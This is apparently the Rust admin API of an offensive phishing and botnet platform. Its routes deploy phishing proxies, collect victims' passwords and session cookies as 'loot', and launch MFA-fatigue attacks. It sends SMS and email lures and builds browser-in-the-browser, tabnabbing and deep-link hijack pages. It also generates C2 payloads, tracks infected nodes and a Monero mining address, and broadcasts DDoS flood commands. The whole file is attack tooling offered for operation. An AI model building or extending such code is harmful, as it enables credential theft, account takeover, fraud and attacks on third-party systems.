use serde_json::json;
use crate::application::service::PhishingService;
use axum::{
    http::StatusCode,
    response::IntoResponse,
    routing::{get, post, any},
    Json, Router,
    extract::{State, Request, WebSocketUpgrade, ws::{WebSocket, Message}},
    middleware::{self, Next},
};
use tower_http::services::{ServeDir, ServeFile};
use std::sync::Arc;
use std::path::PathBuf;
use serde::Serialize;
use futures_util::{sink::SinkExt, stream::StreamExt};
use serde::Deserialize;
use crate::application::smishing::SmishingConfig;
use crate::application::ghost::GhostSessionPayload;
use crate::application::mailer::SmtpConfig;
#[derive(Clone)]
pub struct AppState {
    pub service: Arc<PhishingService>,
}

pub struct AdminApi {
    port: u16,
    service: Arc<PhishingService>,
    api_key: String,
    frontend_path: PathBuf,
}

impl AdminApi {
    pub fn new(port: u16, service: Arc<PhishingService>, api_key: String, frontend_path: PathBuf) -> Self {
        Self { port, service, api_key, frontend_path }
    }



    pub async fn run(&self) -> anyhow::Result<()> {
        let state = AppState {
            service: self.service.clone(),
        };
        
        let api_key = self.api_key.clone();
        
        // Middleware for API only
        let auth_middleware = axum::middleware::from_fn(move |req: axum::http::Request<axum::body::Body>, next: axum::middleware::Next| {
            let api_key = api_key.clone();
            async move {
                if let Some(val) = req.headers().get("X-API-Key") {
                    if val == api_key.as_str() {
                        return next.run(req).await;
                    }
                }
                
                // Query Param Fallback for WebSocket
                if let Some(query) = req.uri().query() {
                    let _params: std::collections::HashMap<String, String> = serde_json::from_str(&format!("{{ {} }}", query.replace('&', "\", \"").replace('=', "\": \""))).unwrap_or_default();
                    // Basic parsing hack, better to use `url::form_urlencoded`

// --- Mailer Handlers ---
                     if query.contains(&format!("token={}", api_key)) {
                         return next.run(req).await;
                     }
                }

                (StatusCode::UNAUTHORIZED, "Unauthorized").into_response()
            }
        });

        // API Router (Protected)
        let api_routes = Router::new()
            // Core Resources
            .route("/phishlets", get(list_phishlets))
            .route("/phishlets/:name", get(get_phishlet))
            .route("/phishlets/deploy", post(deploy_phishlet))
            .route("/phishlets/instant", post(create_instant_phish))
            .route("/sessions", get(list_sessions))
            .route("/sessions/:id", axum::routing::delete(delete_session))
            .route("/blacklist", post(add_blacklist))
            .route("/lures/:id", get(get_lure))
            .route("/server/shutdown", post(server_shutdown))
            
            // Actions
            .route("/action/smish", axum::routing::post(trigger_smish))
            .route("/action/voice", axum::routing::post(trigger_voice))
            
            // Hydra (Campaigns)
            .route("/hydra/campaigns/create", post(create_campaign))
            
            // Zeus (Attacks)
            .route("/zeus/attack", post(zeus_attack))
            
            // Overlord (Stats)
            .route("/overlord/stats", get(overlord_stats))
            .route("/overlord/campaigns", get(overlord_campaigns))
            .route("/overlord/loot", get(overlord_loot))
            
            // Venom (Propagation)
            .route("/venom/generate", post(venom_generate))
            
            // Chameleon (Analysis)
            .route("/chameleon/analyze", post(chameleon_analyze))
            .route("/chameleon/adapt", post(chameleon_adapt))
            
            // Titan (Obfuscation)
            .route("/titan/obfuscate", post(titan_obfuscate))
            
            // Ghost (Streaming)
            .route("/ghost/stream", post(ghost_stream))
            
            // Void (Interaction)
            .route("/void/connect/:session_id", any(void_connect))
            .route("/void/start", post(void_start_session))
            .route("/void/fingerprint", post(void_fingerprint))
            .route("/config/fingerprint", post(set_fingerprint_config))
            .route("/config/domain", post(config_domain))
            
            // Harpy (Hijacking)
            .route("/harpy/hijack", post(harpy_hijack))
            
            // Medusa (Lures)
            .route("/medusa/qr", get(medusa_qr))
            .route("/medusa/bitb", get(medusa_bitb))
            .route("/medusa/tabnabbing", get(medusa_tabnabbing))
            
            // Rondo (Botnet)
            .route("/rondo/scan", post(rondo_scan))
            .route("/rondo/deploy", post(handle_rondo_deploy))
            .route("/rondo/shotgun", get(rondo_shotgun_vulns))
            .route("/rondo/stats", get(rondo_stats))
            .route("/rondo/config", post(rondo_update_config))
            .route("/rondo/ddos", post(rondo_ddos))
            
            // Mailer
            .route("/mailer/preview", post(preview_email_lure))
            .route("/mailer/send", post(send_email_lure))
            .route("/config/smtp", post(config_smtp))

            // Logs
            .route("/logs/stream", any(logs_stream))
            
            // Utilities
            .route("/puppeteer/dump", post(puppeteer_dump))
            .layer(auth_middleware) // Apply Auth first (inner layer)
            .layer(tower_http::cors::CorsLayer::permissive()) // Allow CORS for Dev (outer layer - handles preflight)
            .layer(middleware::from_fn(security_headers)) // Apply Security Headers (outermost)
            .with_state(state.clone());

        // Static Files Router (Public)
        // Serve the 'dist' folder from the React app
        // Add fallback to index.html for SPA routing
        let serve_dir = ServeDir::new(&self.frontend_path)
            .not_found_service(ServeFile::new(self.frontend_path.join("index.html")));

        let app = Router::new()
            .nest("/api", api_routes)
            .nest_service("/", serve_dir);
            
        let addr = std::net::SocketAddr::from(([0, 0, 0, 0], self.port));
        println!("Admin API listening on http://{}", addr);

        let listener = tokio::net::TcpListener::bind(addr).await?;
        axum::serve(listener, app).await?;

        Ok(())
    }
}

// Handlers

// Models
#[derive(Serialize)]
struct SessionDto {
    id: String,
    username: Option<String>,
    password: Option<String>,
    tokens_captured: bool,
}

#[derive(Serialize)]
struct PhishletDto {
    name: String,
    // Add more fields if needed
}

// Security Headers Middleware
async fn security_headers(req: Request, next: Next) -> impl IntoResponse {
    let mut response = next.run(req).await;
    let headers = response.headers_mut();
    headers.insert("Strict-Transport-Security", "max-age=31536000; includeSubDomains".parse().unwrap());
    headers.insert("X-Content-Type-Options", "nosniff".parse().unwrap());
    headers.insert("X-Frame-Options", "DENY".parse().unwrap());
    // CSP: Allow scripts/styles/images from self and https (CDN). Allow websockets.
    headers.insert("Content-Security-Policy", "default-src 'self' https:; script-src 'self' 'unsafe-inline' 'unsafe-eval' https:; style-src 'self' 'unsafe-inline' https:; img-src 'self' data: https:; font-src 'self' data: https:; connect-src 'self' wss: https:;".parse().unwrap());
    response
}

// --- Handlers ---

async fn server_shutdown(State(_state): State<AppState>) -> impl IntoResponse {
    // In a real app, verify strict permissions or a secondary confirmation code.
    println!("CRITICAL: Remote Kill-Switch activated. Shutting down.");
    
    // Spawn a background task to kill the process after a brief delay
    // This allows the response to be sent back to the client first.
    tokio::spawn(async {
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
        std::process::exit(0);
    });

    "Shutting down initiated."
}

async fn list_sessions(State(state): State<AppState>) -> impl IntoResponse {
    match state.service.get_all_sessions().await {
        Ok(sessions) => {
             let dtos: Vec<SessionDto> = sessions.into_iter().map(|s| SessionDto {
                 id: s.id,
                 username: s.username,
                 password: s.password,
                 tokens_captured: !s.cookie_tokens.is_empty(),
             }).collect();
             (StatusCode::OK, Json(dtos)).into_response()
        },
        Err(_) => (StatusCode::INTERNAL_SERVER_ERROR, "Failed to fetch sessions").into_response(),
    }
}

async fn delete_session(State(state): State<AppState>, axum::extract::Path(id): axum::extract::Path<String>) -> impl IntoResponse {
    match state.service.delete_session(&id).await {
        Ok(_) => StatusCode::OK.into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Delete Error: {}", e)).into_response(),
    }
}

async fn list_phishlets(State(state): State<AppState>) -> impl IntoResponse {
    match state.service.get_phishlets().await {
         Ok(phishlets) => {
             let dtos: Vec<PhishletDto> = phishlets.into_iter().map(|p| PhishletDto {
                 name: p.name,
             }).collect();
             (StatusCode::OK, Json(dtos)).into_response()
         },
         Err(_) => (StatusCode::INTERNAL_SERVER_ERROR, "Failed to fetch phishlets").into_response(),
    }
}

async fn get_phishlet(State(state): State<AppState>, axum::extract::Path(name): axum::extract::Path<String>) -> impl IntoResponse {
    match state.service.get_phishlet_by_name(&name).await {
        Ok(Some(p)) => (StatusCode::OK, Json(serde_json::json!({ "name": p.name }))).into_response(),
        Ok(None) => StatusCode::NOT_FOUND.into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Error: {}", e)).into_response(),
    }
}

#[derive(Deserialize)]
struct DeployPhishletRequest {
    name: String,
}

async fn deploy_phishlet(State(state): State<AppState>, Json(payload): Json<DeployPhishletRequest>) -> impl IntoResponse {
    // Logic: Verify it exists. In a real app, this might trigger a reload or activation workflow.
    // For now, since they are pre-loaded, we verify existence and return the active URL.
    match state.service.get_phishlet_by_name(&payload.name).await {
        Ok(Some(p)) => {
             // Return success with domain info
             let base = state.service.get_base_domain();
             let landing = format!("https://{}.{}{}", p.name, base, p.login.path); 
             state.service.log(format!("Phishlet Template Deployed: {}", p.name)); // Log event
             state.service.set_active_lure(landing.clone());
             (StatusCode::OK, Json(serde_json::json!({ 
                 "name": p.name, 
                 "status": "deployed",
                 "landing_url": landing 
             }))).into_response()
        },
        Ok(None) => (StatusCode::NOT_FOUND, "Phishlet Template Not Found. Please ensure YAML exists in phishlets/ directory.").into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Deploy Error: {}", e)).into_response(),
    }
}

#[derive(Deserialize)]
struct InstantPhishRequest {
    target_url: String,
}

async fn create_instant_phish(State(state): State<AppState>, Json(payload): Json<InstantPhishRequest>) -> impl IntoResponse {
    match state.service.create_instant_phishlet(&payload.target_url).await {
        Ok(name) => (StatusCode::OK, Json(serde_json::json!({ "name": name, "status": "deployed" }))).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Instant Phish Error: {}", e)).into_response(),
    }
}

#[derive(Deserialize)]
struct BlacklistAddRequest {
    ip: String,
}

async fn add_blacklist(State(state): State<AppState>, Json(payload): Json<BlacklistAddRequest>) -> impl IntoResponse {
    match state.service.add_to_blacklist(&payload.ip).await {
        Ok(_) => StatusCode::OK.into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Blacklist Error: {}", e)).into_response(),
    }
}

async fn get_lure(State(state): State<AppState>, axum::extract::Path(id): axum::extract::Path<String>) -> impl IntoResponse {
    match state.service.get_lure_by_id(&id).await {
        Ok(Some(l)) => {
            // Use rewriter.to_phishing_url to resolve warning
            let phishlets = state.service.get_phishlets().await.unwrap_or_default();
            let phishlet = phishlets.iter().find(|p| p.name == l.phishlet_name);
            let mut res = serde_json::to_value(&l).unwrap_or(json!({}));
            
            if let Some(p) = phishlet {
                let target = format!("https://{}{}", l.hostname, l.path);
                let phishing_url = state.service.get_rewriter().to_phishing_url(&target, p);
                res["phishing_url"] = json!(phishing_url);
            }

            (StatusCode::OK, Json(res)).into_response()
        },
        Ok(None) => StatusCode::NOT_FOUND.into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Error: {}", e)).into_response(),
    }
}

// Advanced Module Handlers

#[derive(Deserialize)]
struct SmishRequest {
    numbers: Vec<String>,
    message: String,
    provider: String, // "adb", "twilio"
    // Optional config overrides
    twilio_sid: Option<String>,
    twilio_token: Option<String>,
    twilio_sender: Option<String>,
}

async fn trigger_smish(State(state): State<AppState>, Json(payload): Json<SmishRequest>) -> impl IntoResponse {
    let config = SmishingConfig {
        provider: payload.provider,
        twilio_sid: payload.twilio_sid,
        twilio_token: payload.twilio_token,
        twilio_sender: payload.twilio_sender,
    };
    
    match state.service.send_sms_broadcast(payload.numbers, payload.message, config).await {
        Ok(count) => (StatusCode::OK, format!("Sent to {} recipients", count)).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Smish Error: {}", e)).into_response(),
    }
}

#[derive(Deserialize)]
struct VoiceRequest {
    text: String,
    voice_id: Option<String>,
}

async fn trigger_voice(State(state): State<AppState>, Json(payload): Json<VoiceRequest>) -> impl IntoResponse {
    let voice = payload.voice_id.unwrap_or_else(|| "google_en".to_string());
    match state.service.generate_voice_lure(&payload.text, &voice).await {
        Ok(path) => (StatusCode::OK, Json(serde_json::json!({ "audio_url": path }))).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Voice Error: {}", e)).into_response(),
    }
}

// Singularity Handlers

async fn ghost_stream(State(state): State<AppState>, Json(payload): Json<GhostSessionPayload>) -> impl IntoResponse {
    match state.service.ghost_service.handle_stream(payload).await {
         Ok(_) => StatusCode::OK,
         Err(e) => {
             eprintln!("Ghost Stream Error: {}", e);
             StatusCode::INTERNAL_SERVER_ERROR
         }
    }.into_response()
}

#[derive(Deserialize)]
struct HydraCampaignRequest {
    subdomain: String,
    target: String,
    lure_path: String,
    domain_pool: Option<Vec<String>>,
    allowed_countries: Option<Vec<String>>,
    operating_hours: Option<(u8, u8)>,
}

async fn create_campaign(State(state): State<AppState>, Json(payload): Json<HydraCampaignRequest>) -> impl IntoResponse {
    let allowed_countries = payload.allowed_countries.unwrap_or_default();
    let domain_pool = payload.domain_pool.unwrap_or_default();
    match state.service.hydra_service.register_campaign(payload.subdomain, payload.target, payload.lure_path, domain_pool, allowed_countries, payload.operating_hours) {
        Ok(_) => (StatusCode::OK, "Campaign Registered").into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Hydra Error: {}", e)).into_response(),
    }
}

#[derive(Deserialize)]
struct ZeusAttackRequest {
    target: String,
    type_: String, // "push", "sms", etc
}

async fn zeus_attack(State(state): State<AppState>, Json(payload): Json<ZeusAttackRequest>) -> impl IntoResponse {
    // We need the target URL for MFA Fatigue
    let target_url = match state.service.session_repo.find_by_id(&payload.target).await {
        Ok(Some(session)) => {
            let phishlets: Vec<crate::domain::model::Phishlet> = state.service.phishlet_repo.list_all().await.unwrap_or_else(|_| Vec::new());
            if let Some(phishlet) = phishlets.iter().find(|p| p.name == session.phishlet_name) {
                format!("https://{}{}", phishlet.login.domain, phishlet.login.path) 
            } else {
                "https://google.com".to_string()
            }
        },
        _ => "https://google.com".to_string(),
    };

    let attacks = state.service.zeus_service.get_active_attacks();
    if attacks.len() > 10 {
        state.service.zeus_service.stop_attack(&attacks[0]).ok();
    }

    match state.service.zeus_service.start_attack(payload.target, target_url, &payload.type_) {
        Ok(_) => (StatusCode::OK, "Zeus Attack Launched").into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Zeus Error: {}", e)).into_response(),
    }
}

// Overlord Handlers

#[derive(Serialize)]
struct OverlordStats {
    active_sessions: usize,
    total_campaigns: usize,
    captured_creds: usize,
    botnet_size: usize,
    avg_victim_score: u32,
    domain_health: String,
    active_lure: Option<String>,
}

async fn overlord_stats(State(state): State<AppState>) -> impl IntoResponse {
    // Real Stats Implementation
    let campaigns = state.service.hydra_service.list_campaigns().len();
    
    // Fetch real session stats from repository via Service
    let sessions = match state.service.get_all_sessions().await {
        Ok(s) => s,
        Err(_) => vec![],
    };
    
    let active = sessions.len();
    let captured = sessions.iter().filter(|s| !s.cookie_tokens.is_empty()).count();

    let botnet_size = state.service.rondo_service.bot_count.load(std::sync::atomic::Ordering::Relaxed);

    // Dynamic Scores
    let avg_score = if active > 0 {
        sessions.iter().map(|s| {
             // Basic heuristic: check username/password and cookie count
             let mut sc = 0;
             if s.username.is_some() { sc += 20; }
             if s.password.is_some() { sc += 30; }
             sc += s.cookie_tokens.len() as u32 * 10;
             sc
        }).sum::<u32>() / active as u32
    } else {
        0
    };

    let health = if botnet_size > 0 && active > 0 {
        "Optimal".to_string()
    } else if active > 0 {
        "Degraded (No Bots)".to_string()
    } else {
        "Idle".to_string()
    };

    let active_lure = state.service.get_active_lure();

    (StatusCode::OK, Json(OverlordStats {
        active_sessions: active,
        total_campaigns: campaigns,
        captured_creds: captured,
        botnet_size,
        avg_victim_score: avg_score,
        domain_health: health,
        active_lure,
    })).into_response()
}

async fn overlord_campaigns(State(state): State<AppState>) -> impl IntoResponse {
    let campaigns = state.service.hydra_service.list_campaigns();
    (StatusCode::OK, Json(campaigns)).into_response()
}

#[derive(Deserialize)]
struct ConfigDomainRequest {
    domain: String,
    email: Option<String>,
}

async fn config_domain(State(state): State<AppState>, Json(payload): Json<ConfigDomainRequest>) -> impl IntoResponse {
    state.service.set_base_domain(payload.domain.clone());
    state.service.log(format!("Base Domain Updated: {}", payload.domain));
    
    // Persist to .env
    let email_env = payload.email.as_deref().unwrap_or("");
    let env_content = format!("BASE_DOMAIN={}\nACME_EMAIL={}\n", payload.domain, email_env);
    
    if let Err(e) = std::fs::write(".env", env_content) {
        state.service.log(format!("Failed to save .env: {}", e));
    } else {
        state.service.log("Configuration saved to .env".to_string());
    }

    (StatusCode::OK, "Domain & SSL Configured. Restart required for SSL.").into_response()
}

// Reuse Session Repo methods or expose new one?
// We have `GET /api/sessions`. Let's assume Overlord Loot just reuses `GET /api/sessions` but filtered.
// Or create a dedicated one `overlord_loot` that returns simplified credential info.
async fn overlord_loot(State(state): State<AppState>) -> impl IntoResponse {
    // Return all sessions that are "Captured"
    // We need to implement `list_captured` in SessionRepo or filter here.
    // Fetch all for now.
    match state.service.list_sessions().await {
        Ok(params) => (StatusCode::OK, Json(params)).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Error: {}", e)).into_response(),
    }
}

// Venom Handlers
use crate::application::venom::VenomPayload;

async fn venom_generate(State(state): State<AppState>, Json(payload): Json<VenomPayload>) -> impl IntoResponse {
    match state.service.venom_service.mass_propagate(payload) {
        Ok(map) => (StatusCode::OK, Json(map)).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Venom Error: {}", e)).into_response(),
    }
}

// Chameleon Handlers
#[derive(Deserialize)]
struct ChameleonPayload {
    target: String,
}

async fn chameleon_analyze(State(state): State<AppState>, Json(payload): Json<ChameleonPayload>) -> impl IntoResponse {
    let data = state.service.chameleon_service.analyze_target(&payload.target);
    (StatusCode::OK, Json(data)).into_response()
}

// Titan Handlers
use crate::application::titan::{TitanPayload, TitanResponse};

async fn titan_obfuscate(State(state): State<AppState>, Json(payload): Json<TitanPayload>) -> impl IntoResponse {
    let obfuscated = state.service.titan_service.generate_titan_lure(&payload.html, payload.turbo);
    (StatusCode::OK, Json(TitanResponse { obfuscated_html: obfuscated })).into_response()
}





async fn void_connect(
    ws: WebSocketUpgrade,
    State(state): State<AppState>,
    axum::extract::Path(session_id): axum::extract::Path<String>
) -> impl IntoResponse {
    ws.on_upgrade(move |socket| handle_void_socket(socket, state.service.clone(), session_id))
}

async fn handle_void_socket(socket: WebSocket, service: Arc<PhishingService>, session_id: String) {
    let (mut sender, mut receiver) = socket.split();

    let service_recv = service.clone();
    let session_recv = session_id.clone();
    
    // Spawn Input Receiver
    let mut recv_task = tokio::spawn(async move {
        while let Some(msg_result) = receiver.next().await {
            if let Ok(msg) = msg_result {
                if let Message::Text(text) = msg {
                     // Format: "mouse,x,y" or "key,char"
                     let parts: Vec<&str> = text.split(',').collect();
                     if parts[0] == "mouse" && parts.len() == 3 {
                         if let (Ok(x), Ok(y)) = (parts[1].parse::<f64>(), parts[2].parse::<f64>()) {
                             let _ = service_recv.void_service.send_click(&session_recv, x, y);
                         }
                     }
                }
            }
        }
    });

    let service_stream = service.clone();
    let session_stream = session_id.clone();

    // Spawn Video Streamer
    let mut stream_task = tokio::spawn(async move {
        let mut interval = tokio::time::interval(std::time::Duration::from_millis(100)); // 10 FPS
        loop {
            interval.tick().await;
            match service_stream.void_service.get_screenshot(&session_stream) {
                Ok(data) => {
                    if sender.send(Message::Binary(data)).await.is_err() {
                        break;
                    }
                },
                Err(_) => {
                     // Session dead
                }
            }
        }
    });

    tokio::select! {
        _ = (&mut recv_task) => { stream_task.abort(); },
        _ = (&mut stream_task) => { recv_task.abort(); },
    };
}

// Titan Handler was missing? It seems it was added above in previous diffs but let's double check.
// Duplicate removed.

// Harpy Handlers
#[derive(Deserialize)]
struct HarpyRequest {
    scheme: String,
    fallback: String,
}

async fn harpy_hijack(State(state): State<AppState>, Json(payload): Json<HarpyRequest>) -> impl IntoResponse {
    let html = state.service.harpy_service.generate_deep_link_hijack(&payload.scheme, &payload.fallback);
    (StatusCode::OK, html).into_response() // Return Raw HTML
}

// Medusa Handlers
#[derive(Deserialize)]
struct QrRequest {
    url: String,
}

async fn medusa_qr(State(state): State<AppState>, axum::extract::Query(params): axum::extract::Query<QrRequest>) -> impl IntoResponse {
    match state.service.medusa_service.generate_qr_code(&params.url) {
        Ok(png_data) => {
             axum::response::Response::builder()
                .header("Content-Type", "image/png")
                .body(axum::body::Body::from(png_data))
                .unwrap()
                .into_response()
        },
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("QR Error: {}", e)).into_response(),
    }
}

#[derive(Deserialize)]
struct BitbRequest {
    fake: String,     // fake_url
    real: String,     // real_lure_url
    provider: Option<String>, 
}

async fn medusa_bitb(State(state): State<AppState>, axum::extract::Query(params): axum::extract::Query<BitbRequest>) -> impl IntoResponse {
    // Decision: use advanced if real is provided, else standard.
    // Frontend provides both 'fake' and 'real' for advanced.
    let html = if params.real.is_empty() {
         let p = params.provider.clone().unwrap_or_else(|| "google".to_string());
         state.service.medusa_service.generate_bitb_html(&params.fake, &p)
    } else {
         state.service.medusa_service.generate_bitb_html_advanced(&params.fake, &params.real)
    };
    
    (StatusCode::OK, html).into_response()
}

#[derive(Deserialize)]
struct TabnabbingRequest {
    url: String,
}

async fn medusa_tabnabbing(State(state): State<AppState>, axum::extract::Query(params): axum::extract::Query<TabnabbingRequest>) -> impl IntoResponse {
    let script = state.service.medusa_service.generate_tabnabbing_script(&params.url);
    (StatusCode::OK, script).into_response()
}

// Void Trigger
#[derive(Deserialize)]
struct VoidStartReq { // Renamed from VoidStartRequest as per instruction's usage
    target: String,
}

async fn void_start_session(
    State(state): State<AppState>,
    Json(payload): Json<VoidStartReq>,
) -> impl IntoResponse {
    match state.service.void_service.start_session(&payload.target) { // Kept state.service.void_service
        Ok(sid) => (StatusCode::OK, Json(serde_json::json!({ "session_id": sid }))).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, Json(serde_json::json!({ "error": e.to_string() }))).into_response(),
    }
}

async fn void_fingerprint(
    State(state): State<AppState>,
    Json(payload): Json<VoidStartReq>, // Re-using target field
) -> impl IntoResponse {
    match state.service.void_service.get_fingerprint(&payload.target) { // Kept state.service.void_service
        Ok(fp) => (StatusCode::OK, Json(serde_json::json!(fp))).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, Json(serde_json::json!({ "error": e.to_string() }))).into_response(),
    }
}

// Chameleon Adapt
#[derive(Deserialize)]
struct ChameleonAdaptRequest {
    html: String,
    brand_data: crate::application::chameleon::BrandData,
}

async fn chameleon_adapt(State(state): State<AppState>, Json(payload): Json<ChameleonAdaptRequest>) -> impl IntoResponse {
    let adapted = state.service.chameleon_service.adapt_html(&payload.html, &payload.brand_data);
    (StatusCode::OK, Json(serde_json::json!({ "adapted_html": adapted }))).into_response()
}

// Config Handlers
async fn set_fingerprint_config(
    State(state): State<AppState>,
    Json(payload): Json<crate::domain::types::Fingerprint>,
) -> impl IntoResponse {
    state.service.set_fingerprint(payload);
    (StatusCode::OK, "Fingerprint Profile Activated").into_response()
}
// Rondo Handlers
#[derive(Deserialize)]
struct RondoScanRequest {
    target: String,
}

async fn rondo_scan(State(state): State<AppState>, Json(payload): Json<RondoScanRequest>) -> impl IntoResponse {
    match state.service.rondo_service.scan_nextjs(&payload.target).await {
        Ok(vulnerable) => (StatusCode::OK, Json(serde_json::json!({ "target": payload.target, "vulnerable": vulnerable }))).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Scan Error: {}", e)).into_response(),
    }
}

#[derive(Deserialize)]
struct PuppeteerDumpRequest {
    url: String,
}

async fn puppeteer_dump(State(state): State<AppState>, Json(payload): Json<PuppeteerDumpRequest>) -> impl IntoResponse {
    match state.service.puppeteer_service.dump_page_html(&payload.url) {
        Ok(html) => (StatusCode::OK, html).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, format!("Puppeteer Error: {}", e)).into_response(),
    }
}

#[derive(Deserialize)]
struct RondoDeployRequest {
    c2_server: String,
    _filename: Option<String>,
}

async fn handle_rondo_deploy(State(state): State<AppState>, Json(payload): Json<RondoDeployRequest>) -> impl IntoResponse {
    let payload_script = state.service.rondo_service.generate_custom_payload(&payload.c2_server).await;
    (StatusCode::OK, payload_script).into_response()
}

async fn rondo_shotgun_vulns(State(state): State<AppState>) -> impl IntoResponse {
    let vulns = state.service.rondo_service.list_shotgun_vulns();
    (StatusCode::OK, Json(vulns)).into_response()
}

async fn rondo_stats(State(state): State<AppState>) -> impl IntoResponse {
    let bot_count = state.service.rondo_service.get_bot_count();
    let nodes = state.service.rondo_service.get_infections().await;
    let xmr = state.service.rondo_service.xmr_address.read().await.clone();
    let c2 = state.service.rondo_service.c2_url.read().await.clone();
    
    let tasks = state.service.rondo_service.get_active_tasks();
    
    Json(json!({ 
        "bot_count": bot_count, 
        "active_tasks": tasks,
        "nodes": nodes,
        "xmr_address": xmr,
        "c2_url": c2,
        "status": "ONLINE" 
    })).into_response()
}

#[derive(Deserialize)]
struct RondoConfigRequest {
    xmr_address: String,
    c2_url: String,
}

async fn rondo_update_config(State(state): State<AppState>, Json(payload): Json<RondoConfigRequest>) -> impl IntoResponse {
    state.service.rondo_service.update_config(payload.xmr_address, payload.c2_url).await;
    StatusCode::OK
}

#[derive(Deserialize)]
struct RondoDdosRequest {
    target: String,
    method: String,
}

async fn rondo_ddos(State(state): State<AppState>, Json(payload): Json<RondoDdosRequest>) -> impl IntoResponse {
    let cmd = state.service.rondo_service.generate_ddos_command(&payload.target, &payload.method);
    (StatusCode::OK, format!("Flood command broadcasted: {}", cmd)).into_response()
}

async fn logs_stream(
    ws: WebSocketUpgrade,
    State(state): State<AppState>,
) -> impl IntoResponse {
    ws.on_upgrade(move |socket| handle_logs_socket(socket, state.service))
}

async fn handle_logs_socket(mut socket: WebSocket, service: Arc<PhishingService>) {
    let mut rx = service.subscribe_logs();
    loop {
        match rx.recv().await {
            Ok(msg) => {
                if socket.send(Message::Text(msg)).await.is_err() {
                    break;
                }
            },
            Err(tokio::sync::broadcast::error::RecvError::Lagged(_)) => {
                // Skip lagged messages
                continue;
            },
            Err(tokio::sync::broadcast::error::RecvError::Closed) => {
                break;
            }
        }
    }
}

// --- Mailer Handlers ---

#[derive(Deserialize)]
struct MailerPreviewRequest {
    topic: String,
    target_url: String,
    sender_name: String,
}

async fn preview_email_lure(state: State<AppState>, Json(payload): Json<MailerPreviewRequest>) -> impl IntoResponse {
    match state.service.siren_service.generate_email_lure(&payload.topic, &payload.target_url, &payload.sender_name).await {
        Ok((subject, body)) => Json(serde_json::json!({ "subject": subject, "body_html": body })).into_response(),
        Err(e) => (StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response()
    }
}

#[derive(Deserialize)]
struct MailerSendRequest {
    to: Vec<String>,
    subject: String,
    body_html: String,
}

async fn send_email_lure(state: State<AppState>, Json(payload): Json<MailerSendRequest>) -> impl IntoResponse {
    let mut success_count = 0;
    let mut error_count = 0;
    
    for email in payload.to {
        match state.service.mailer_service.send_email(&email, &payload.subject, &payload.body_html, true).await {
            Ok(_) => success_count += 1,
            Err(e) => {
                eprintln!("Failed to send to {}: {}", email, e);
                error_count += 1;
            }
        }
    }
    
    Json(serde_json::json!({
        "status": "completed",
        "sent": success_count,
        "failed": error_count
    })).into_response()
}

async fn config_smtp(state: State<AppState>, Json(payload): Json<SmtpConfig>) -> impl IntoResponse {
    state.service.mailer_service.update_config(payload);
    Json(serde_json::json!({ "status": "updated" })).into_response()
}
